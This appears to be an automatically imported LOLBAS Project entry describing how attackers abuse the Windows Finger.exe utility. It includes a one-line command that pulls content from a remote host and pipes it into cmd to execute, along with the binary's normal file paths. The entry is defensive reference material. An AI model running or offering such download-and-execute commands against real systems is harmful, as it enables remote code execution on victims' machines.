---
title: "Finger.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Finger.exe

Displays information about a user or users on a specified remote computer that is running the Finger service or daemon

## How attackers use it
- **Download** (T1105): Downloads payload from remote Finger server. This example connects to "example.host.com" asking for user "user"; the result could contain malicious shellcode which is executed by the cmd process.
  `finger user@example.host.com | more +2 | cmd`

## Normal locations
- `c:\windows\system32\finger.exe`
- `c:\windows\syswow64\finger.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
